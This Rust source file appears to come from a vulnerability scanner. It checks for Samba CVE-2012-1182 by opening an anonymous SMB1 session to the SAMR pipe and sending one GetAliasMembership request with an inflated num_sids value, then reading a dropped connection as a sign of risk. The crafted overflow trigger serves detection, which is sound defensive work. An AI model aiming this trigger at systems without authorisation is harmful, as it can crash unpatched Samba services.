// SPDX-License-Identifier: AGPL-3.0-only
//! Bounded Samba CVE-2012-1182 SAMR GetAliasMembership indicator.
//!
//! Credential-free SMB1 NULL session opens IPC$ `\PIPE\samr`, binds SAMR, and
//! sends one GetAliasMembership with elevated `num_sids`. Risk on control-plane
//! drop after that single request; an MSRPC fault reply is a patched-class
//! observation. No heap spray beyond one request; no shell.
use crate::{
    native_wire::{Endpoint, Error, Session},
    protocol_checks::ResultRow,
};
use std::{collections::BTreeMap, time::Duration};

const ID: &str = "native-samba-cve-2012-1182";
const TITLE: &str = "Samba SAMR GetAliasMembership elevated num_sids indicator";
const RECOMMENDATION: &str = "Upgrade Samba past CVE-2012-1182 fixed releases and restrict anonymous IPC$/SAMR exposure. A drop after one elevated num_sids call is a qualified indicator, not confirmed remote code execution.";

const SMB1_MAGIC: &[u8] = &[0xff, b'S', b'M', b'B'];
const SMB_HEADER: usize = 32;
const MAX_SMB: usize = 16384;
const NEGOTIATE: u8 = 0x72;
const SESSION_SETUP: u8 = 0x73;
const TREE_CONNECT: u8 = 0x75;
const NT_CREATE: u8 = 0xa2;
const WRITE_ANDX: u8 = 0x2f;
const READ_ANDX: u8 = 0x2e;
const CLOSE: u8 = 0x04;
const FLAGS2: u16 = 0x4000 | 0x0040 | 0x0001;
const SAMR_UUID: [u8; 16] = [
    0x78, 0x57, 0x34, 0x12, 0x34, 0x12, 0xcd, 0xab, 0xef, 0, 1, 0x23, 0x45, 0x67, 0x89, 0xac,
];
const NDR32: [u8; 20] = [
    4, 0x5d, 0x88, 0x8a, 0xeb, 0x1c, 0xc9, 0x11, 0x9f, 0xe8, 8, 0, 0x2b, 0x10, 0x48, 0x60, 2, 0, 0,
    0,
];
const GET_ALIAS_MEMBERSHIP: u16 = 16;
const ELEVATED_NUM_SIDS: u32 = 4096;

const RISK_EVIDENCE: &str = "One pinned, credential-free SMB1 sequence on selected TCP/445 completed NEGOTIATE, NULL SESSION_SETUP, IPC$ TREE_CONNECT, NT_CREATE of \\PIPE\\samr, DCE bind to SAMR, and one GetAliasMembership with elevated num_sids. The peer dropped the connection after that single request (no further MSRPC reply). Detection only: no heap spray beyond one request, no shell, credential or write beyond the indicator stub.";

const OBSERVED_EVIDENCE: &str = "One pinned, credential-free SMB1 sequence on selected TCP/445 completed NEGOTIATE, NULL SESSION_SETUP, IPC$ TREE_CONNECT, NT_CREATE of \\PIPE\\samr, DCE bind to SAMR, and one GetAliasMembership with elevated num_sids. The peer returned an MSRPC fault or complete non-drop reply. The unpatched disconnect class was not observed. No heap spray beyond one request and no shell were attempted.";

fn word(bytes: &[u8], at: usize) -> Result<u16, Error> {
    Ok(u16::from_le_bytes(
        bytes
            .get(at..at + 2)
            .ok_or(Error::InvalidResponse)?
            .try_into()
            .map_err(|_| Error::InvalidResponse)?,
    ))
}

fn dword(bytes: &[u8], at: usize) -> Result<u32, Error> {
    Ok(u32::from_le_bytes(
        bytes
            .get(at..at + 4)
            .ok_or(Error::InvalidResponse)?
            .try_into()
            .map_err(|_| Error::InvalidResponse)?,
    ))
}

fn header(command: u8, tid: u16, uid: u16, mid: u16) -> Vec<u8> {
    let mut packet = vec![0; SMB_HEADER];
    packet[..4].copy_from_slice(SMB1_MAGIC);
    packet[4] = command;
    packet[9] = 0x18;
    packet[10..12].copy_from_slice(&FLAGS2.to_le_bytes());
    packet[24..26].copy_from_slice(&tid.to_le_bytes());
    packet[26..28].copy_from_slice(&1u16.to_le_bytes());
    packet[28..30].copy_from_slice(&uid.to_le_bytes());
    packet[30..32].copy_from_slice(&mid.to_le_bytes());
    packet
}

fn framed(payload: Vec<u8>) -> Result<Vec<u8>, Error> {
    if payload.len() > MAX_SMB {
        return Err(Error::ByteLimit);
    }
    let mut framed = (payload.len() as u32).to_be_bytes().to_vec();
    framed.extend(payload);
    Ok(framed)
}

fn negotiate_request() -> Vec<u8> {
    let mut packet = header(NEGOTIATE, 0, 0, 1);
    packet.push(0);
    let mut dialects = vec![0x02];
    dialects.extend_from_slice(b"NT LM 0.12");
    dialects.push(0);
    packet.extend((dialects.len() as u16).to_le_bytes());
    packet.extend(dialects);
    packet
}

fn session_setup_request() -> Vec<u8> {
    let mut packet = header(SESSION_SETUP, 0, 0, 1);
    packet.push(13);
    packet.extend([
        0xff, 0x00, 0x00, 0x00, 0xff, 0xff, 0x01, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x50, 0x00, 0x00, 0x00,
    ]);
    packet.extend([0x04, 0x00]);
    packet.extend([0, 0, 0, 0]);
    packet
}

fn tree_connect_request(server: &str) -> Result<Vec<u8>, Error> {
    let separator = char::from(92);
    let path = format!("{separator}{separator}{server}{separator}IPC$");
    let mut data = path.into_bytes();
    data.push(0);
    data.extend_from_slice(b"?????");
    data.push(0);
    let mut packet = header(TREE_CONNECT, 0, 0, 1);
    packet.push(4);
    packet.extend([0xff, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00]);
    packet.extend((data.len() as u16).to_le_bytes());
    packet.extend(data);
    Ok(packet)
}

fn nt_create_request(tid: u16, uid: u16) -> Result<Vec<u8>, Error> {
    let mut name = b"\\PIPE\\samr".to_vec();
    name.push(0);
    let mut packet = header(NT_CREATE, tid, uid, 1);
    packet.push(24);
    packet.push(0xff);
    packet.push(0);
    packet.extend(0u16.to_le_bytes());
    packet.push(0);
    packet.extend((name.len() as u16).to_le_bytes());
    packet.extend(0u32.to_le_bytes());
    packet.extend(0u32.to_le_bytes());
    packet.extend(0x0200_0000u32.to_le_bytes());
    packet.extend(0u64.to_le_bytes());
    packet.extend(0u32.to_le_bytes());
    packet.extend(3u32.to_le_bytes());
    packet.extend(1u32.to_le_bytes());
    packet.extend(0x0000_0040u32.to_le_bytes());
    packet.extend(2u32.to_le_bytes());
    packet.push(0);
    packet.extend((name.len() as u16).to_le_bytes());
    packet.extend(name);
    Ok(packet)
}

fn write_andx_request(tid: u16, uid: u16, fid: u16, data: &[u8]) -> Result<Vec<u8>, Error> {
    if data.len() > 4096 {
        return Err(Error::ByteLimit);
    }
    let mut packet = header(WRITE_ANDX, tid, uid, 1);
    packet.push(14);
    packet.push(0xff);
    packet.push(0);
    packet.extend(0u16.to_le_bytes());
    packet.extend(fid.to_le_bytes());
    packet.extend(0u32.to_le_bytes());
    packet.extend(0xffff_ffffu32.to_le_bytes());
    packet.extend(0x08u16.to_le_bytes());
    packet.extend(0u16.to_le_bytes());
    packet.extend(0u16.to_le_bytes());
    packet.extend((data.len() as u16).to_le_bytes());
    let data_offset = (SMB_HEADER + 1 + 28 + 2) as u16;
    packet.extend(data_offset.to_le_bytes());
    packet.extend(0u32.to_le_bytes());
    packet.extend((data.len() as u16).to_le_bytes());
    packet.extend(data);
    Ok(packet)
}

fn read_andx_request(tid: u16, uid: u16, fid: u16) -> Vec<u8> {
    let mut packet = header(READ_ANDX, tid, uid, 1);
    packet.push(12);
    packet.push(0xff);
    packet.push(0);
    packet.extend(0u16.to_le_bytes());
    packet.extend(fid.to_le_bytes());
    packet.extend(0u32.to_le_bytes());
    packet.extend(1024u16.to_le_bytes());
    packet.extend(1024u16.to_le_bytes());
    packet.extend(0xffff_ffffu32.to_le_bytes());
    packet.extend(0u16.to_le_bytes());
    packet.extend(0u32.to_le_bytes());
    packet.extend(0u16.to_le_bytes());
    packet
}

fn close_request(tid: u16, uid: u16, fid: u16) -> Vec<u8> {
    let mut packet = header(CLOSE, tid, uid, 1);
    packet.push(3);
    packet.extend(fid.to_le_bytes());
    packet.extend(0xffff_ffffu32.to_le_bytes());
    packet.extend(0u16.to_le_bytes());
    packet
}

fn rpc_packet(kind: u8, id: u32, body: &[u8]) -> Vec<u8> {
    let mut p = vec![5, 0, kind, 3, 0x10, 0, 0, 0];
    p.extend(((16 + body.len()) as u16).to_le_bytes());
    p.extend([0, 0]);
    p.extend(id.to_le_bytes());
    p.extend(body);
    p
}

fn rpc_bind() -> Vec<u8> {
    let mut body = vec![0xb8, 0x10, 0xb8, 0x10, 0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 1, 0];
    body.extend(SAMR_UUID);
    body.extend(1u32.to_le_bytes());
    body.extend(NDR32);
    rpc_packet(11, 1, &body)
}

fn alias_membership_stub() -> Vec<u8> {
    // Single elevated-num_sids request only — no multi-request heap spray.
    let mut stub = vec![b'X'; 20];
    stub.extend(ELEVATED_NUM_SIDS.to_le_bytes());
    stub.extend(b"abcd");
    stub.extend(100u32.to_le_bytes());
    stub.extend(0u32.to_le_bytes());
    stub.extend(100u32.to_le_bytes());
    stub.extend(vec![b'a'; 1000]);
    stub
}

fn rpc_get_alias_membership() -> Vec<u8> {
    let stub = alias_membership_stub();
    let mut body = (stub.len() as u32).to_le_bytes().to_vec();
    body.extend([0, 0]);
    body.extend(GET_ALIAS_MEMBERSHIP.to_le_bytes());
    body.extend(stub);
    rpc_packet(0, 2, &body)
}

fn read_message(session: &mut Session<'_>) -> Result<Vec<u8>, Error> {
    let header = session.exact(4)?;
    if header[0] != 0 {
        return Err(Error::InvalidResponse);
    }
    let size = u32::from_be_bytes(header.try_into().map_err(|_| Error::InvalidResponse)?) as usize;
    if size < SMB_HEADER {
        return Err(Error::InvalidResponse);
    }
    if size > MAX_SMB {
        return Err(Error::ByteLimit);
    }
    session.exact(size)
}

fn status_header(packet: &[u8], command: u8) -> Result<u32, Error> {
    if packet.len() < SMB_HEADER
        || packet.get(..4) != Some(SMB1_MAGIC)
        || packet[4] != command
        || packet[9] & 0x80 == 0
    {
        return Err(Error::InvalidResponse);
    }
    dword(packet, 5)
}

fn accepted_negotiate(packet: &[u8]) -> Result<u32, Error> {
    let status = status_header(packet, NEGOTIATE)?;
    if status != 0 {
        return Ok(status);
    }
    if packet.len() < 69 || *packet.get(32).ok_or(Error::InvalidResponse)? != 17 {
        return Err(Error::InvalidResponse);
    }
    if word(packet, 33)? != 0 {
        return Err(Error::InvalidResponse);
    }
    let byte_count = usize::from(word(packet, 67)?);
    if packet.len() != 69 + byte_count {
        return Err(Error::InvalidResponse);
    }
    Ok(0)
}

fn nt_create_fid(packet: &[u8]) -> Result<u16, Error> {
    let status = status_header(packet, NT_CREATE)?;
    if status != 0 {
        return Err(Error::InvalidResponse);
    }
    if packet.len() < SMB_HEADER + 8 || packet[32] < 34 {
        return Err(Error::InvalidResponse);
    }
    word(packet, SMB_HEADER + 6)
}

fn read_andx_data(packet: &[u8]) -> Result<Vec<u8>, Error> {
    let status = status_header(packet, READ_ANDX)?;
    if status != 0 {
        return Err(Error::InvalidResponse);
    }
    if packet.len() < SMB_HEADER + 25 {
        return Err(Error::InvalidResponse);
    }
    let data_length = word(packet, SMB_HEADER + 11)?;
    let data_offset = word(packet, SMB_HEADER + 13)? as usize;
    let end = data_offset
        .checked_add(usize::from(data_length))
        .ok_or(Error::InvalidResponse)?;
    if end > packet.len() || data_length == 0 || data_length > 1024 {
        return Err(Error::InvalidResponse);
    }
    Ok(packet[data_offset..end].to_vec())
}

fn parse_bind_ack(bytes: &[u8]) -> Result<(), Error> {
    if bytes.len() < 26 || bytes[..3] != [5, 0, 12] {
        return Err(Error::InvalidResponse);
    }
    let size = u16::from_le_bytes(bytes[8..10].try_into().unwrap()) as usize;
    if size != bytes.len() || bytes[4..8] != [0x10, 0, 0, 0] {
        return Err(Error::InvalidResponse);
    }
    let address = u16::from_le_bytes(bytes[24..26].try_into().unwrap()) as usize;
    let at = (26 + address + 3) & !3;
    let result = bytes.get(at..at + 4).ok_or(Error::InvalidResponse)?;
    if result != [0, 0, 0, 0] {
        return Err(Error::InvalidResponse);
    }
    Ok(())
}

enum Reply {
    Risk,
    Patched,
}

enum Failure {
    Wire(Error),
    Refused(String),
}

impl From<Error> for Failure {
    fn from(error: Error) -> Self {
        Self::Wire(error)
    }
}

fn exchange(
    endpoint: Endpoint<'_>,
    timeout: Duration,
    active: &mut dyn FnMut() -> bool,
) -> Result<Reply, Failure> {
    let mut session = Session::connect(endpoint, crate::native_wire::deadline(timeout), active)?;
    session.send(&framed(negotiate_request())?)?;
    let status = accepted_negotiate(&read_message(&mut session)?)?;
    if status != 0 {
        return Err(Failure::Refused(format!(
            "SMB1 negotiation returned status 0x{status:08x}; no SAMR probe was sent"
        )));
    }
    session.send(&framed(session_setup_request())?)?;
    let packet = read_message(&mut session)?;
    let status = status_header(&packet, SESSION_SETUP)?;
    if status != 0 {
        return Err(Failure::Refused(format!(
            "NULL SMB1 session setup refused with status 0x{status:08x}; no SAMR probe was sent"
        )));
    }
    let uid = word(&packet, 28)?;
    session.send(&framed(tree_connect_request(
        &endpoint.address.ip().to_string(),
    )?)?)?;
    let packet = read_message(&mut session)?;
    let status = status_header(&packet, TREE_CONNECT)?;
    if status != 0 {
        return Err(Failure::Refused(format!(
            "IPC$ tree connect refused with status 0x{status:08x}; no SAMR probe was sent"
        )));
    }
    let tid = word(&packet, 24)?;
    if tid == 0 {
        return Err(Failure::Refused(
            "IPC$ tree connect returned no tree id; no SAMR probe was sent".into(),
        ));
    }
    session.send(&framed(nt_create_request(tid, uid)?)?)?;
    let fid = nt_create_fid(&read_message(&mut session)?).map_err(|_| {
        Failure::Refused(
            "\\\\PIPE\\\\samr open was refused; elevated num_sids call was not sent".into(),
        )
    })?;
    session.send(&framed(write_andx_request(tid, uid, fid, &rpc_bind())?)?)?;
    if status_header(&read_message(&mut session)?, WRITE_ANDX)? != 0 {
        let _ = session.send(&framed(close_request(tid, uid, fid))?);
        return Err(Failure::Refused(
            "SAMR bind write failed; elevated num_sids call was not sent".into(),
        ));
    }
    session.send(&framed(read_andx_request(tid, uid, fid))?)?;
    let bind_data = read_andx_data(&read_message(&mut session)?)?;
    if parse_bind_ack(&bind_data).is_err() {
        let _ = session.send(&framed(close_request(tid, uid, fid))?);
        return Err(Failure::Refused(
            "SAMR bind was not accepted; elevated num_sids call was not sent".into(),
        ));
    }

    // Single elevated-num_sids GetAliasMembership only.
    session.send(&framed(write_andx_request(
        tid,
        uid,
        fid,
        &rpc_get_alias_membership(),
    )?)?)?;
    match read_message(&mut session) {
        Ok(packet) => {
            if status_header(&packet, WRITE_ANDX)? != 0 {
                let _ = session.send(&framed(close_request(tid, uid, fid))?);
                return Ok(Reply::Patched);
            }
        }
        Err(Error::InvalidResponse) | Err(Error::Connection) | Err(Error::Deadline) => {
            return Ok(Reply::Risk);
        }
        Err(error) => return Err(Failure::Wire(error)),
    }
    session.send(&framed(read_andx_request(tid, uid, fid))?)?;
    match read_message(&mut session) {
        Ok(packet) => {
            if read_andx_data(&packet).is_err() {
                let _ = session.send(&framed(close_request(tid, uid, fid))?);
                return Ok(Reply::Patched);
            }
            let _ = session.send(&framed(close_request(tid, uid, fid))?);
            Ok(Reply::Patched)
        }
        Err(Error::InvalidResponse) | Err(Error::Connection) | Err(Error::Deadline) => {
            Ok(Reply::Risk)
        }
        Err(error) => Err(Failure::Wire(error)),
    }
}

fn unassessed(reason: &str) -> ResultRow {
    ResultRow {
        id: ID.into(),
        title: TITLE.into(),
        status: "not_assessed".into(),
        severity: "info".into(),
        evidence: format!(
            "Samba CVE-2012-1182 indicator was not assessed: {reason}. No heap spray beyond one request, shell, credential or write beyond the indicator stub was attempted"
        ),
        recommendation: RECOMMENDATION.into(),
        ..Default::default()
    }
}

fn risk() -> ResultRow {
    ResultRow {
        id: ID.into(),
        title: TITLE.into(),
        status: "risk_indicator".into(),
        severity: "high".into(),
        evidence: RISK_EVIDENCE.into(),
        recommendation: RECOMMENDATION.into(),
        details: BTreeMap::from([
            (
                "SAMR call".into(),
                vec![format!(
                    "one GetAliasMembership opnum {GET_ALIAS_MEMBERSHIP} with num_sids={ELEVATED_NUM_SIDS}"
                )],
            ),
            (
                "Outcome class".into(),
                vec!["connection drop after the single elevated request".into()],
            ),
        ]),
    }
}

fn patched() -> ResultRow {
    ResultRow {
        id: ID.into(),
        title: TITLE.into(),
        status: "observed".into(),
        severity: "info".into(),
        evidence: OBSERVED_EVIDENCE.into(),
        recommendation: RECOMMENDATION.into(),
        details: BTreeMap::from([(
            "Outcome class".into(),
            vec!["MSRPC fault or complete non-drop reply after elevated num_sids".into()],
        )]),
    }
}

pub fn run(
    endpoint: Endpoint<'_>,
    timeout: Duration,
    active: &mut dyn FnMut() -> bool,
) -> Vec<ResultRow> {
    if !active() {
        return Vec::new();
    }
    if endpoint.tls {
        return vec![unassessed(
            "no SMB probe was sent because the selected endpoint requires TLS",
        )];
    }
    if !endpoint.is_unicast() {
        return vec![unassessed(
            "no SMB probe was sent because the selected endpoint is not a unicast address",
        )];
    }
    if endpoint.address.port() != 445 {
        return vec![unassessed(
            "this probe is limited to direct SMB framing on TCP/445 and sent no packet",
        )];
    }
    match exchange(endpoint, timeout, active) {
        Ok(Reply::Risk) => vec![risk()],
        Ok(Reply::Patched) => vec![patched()],
        Err(Failure::Wire(Error::Cancelled)) => Vec::new(),
        Err(Failure::Wire(error)) => vec![unassessed(error.reason())],
        Err(Failure::Refused(reason)) => vec![unassessed(&reason)],
    }
}

#[cfg(test)]
#[path = "native_samba_cve_2012_1182_tests.rs"]
mod tests;
